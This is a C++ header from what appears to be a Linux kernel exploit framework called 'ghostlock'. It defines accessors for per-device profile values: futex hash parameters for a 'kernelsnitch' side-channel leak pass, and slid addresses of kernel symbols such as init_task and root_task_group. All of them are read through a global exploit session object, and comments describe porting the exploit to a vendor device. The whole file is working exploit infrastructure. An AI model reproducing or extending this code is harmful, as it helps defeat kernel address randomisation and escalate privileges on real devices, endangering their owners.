#ifndef GHOSTLOCK_PROFILE_ACCESSORS_HPP
#define GHOSTLOCK_PROFILE_ACCESSORS_HPP

#include <cstdint>

#include "kernel/runtime_struct_offsets.h"

namespace ghostlock::profile {
    inline uint32_t kernelsnitch_collisions() {
        return symbol_u32(
            [](const kernel_offsets &v) {
                return v.misc.kernelsnitch_collisions.value_or(0);
            },
            4);
    }

    /* TFY-LX3 port: vendor futex table size override; 0 keeps the CPU-derived
     * default in kernelsnitch::context_init. */
    inline uint64_t futex_hash_table_size() {
        return symbol_u64(
            [](const kernel_offsets &v) {
                return v.misc.futex_hash_table_size.value_or(0);
            },
            0);
    }

    /* TFY-LX3 port: vendor futex hash base adjustment (subtracted from
     * key->both.offset before hashing); 0 keeps upstream jhash2 semantics. */
    inline uint64_t futex_hash_initval_adjust() {
        return symbol_u64(
            [](const kernel_offsets &v) {
                return v.misc.futex_hash_initval_adjust.value_or(0);
            },
            0);
    }

    /* TFY-LX3 port: 0 skips the tag-sweep leak pass (pass 2) in
     * kernelsnitch::context_scan; 1 (absent) keeps the upstream two-pass
     * scan. Presence-aware read on the profile value object: 0 is a real
     * value and must not fall through symbol_u64's 0-collapse, which armed
     * pass 2 in device gates #3/#4 with profile tag_sweep=0. */
    inline uint64_t kernelsnitch_leak_tag_sweep() {
        return ghostlock::session::g_exploit_session.profile
                .kernelsnitch_leak_tag_sweep();
    }

    inline uintptr_t slide_nfulnl_logger() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_nfulnl_logger_image());
    }

    inline uintptr_t slide_loggers_0_1() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_loggers_0_1_image());
    }

    inline uintptr_t slide_random_boot_id_data() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_random_boot_id_data_image());
    }

    inline uintptr_t slide_init_task() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_init_task_image());
    }

    inline uintptr_t slide_root_task_group() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_root_task_group_image());
    }

    inline uintptr_t slide_sysctl_bootid() {
        return ghostlock::session::g_exploit_session.addresses.data_alias(slide_sysctl_bootid_image());
    }
} // namespace ghostlock::profile

#endif
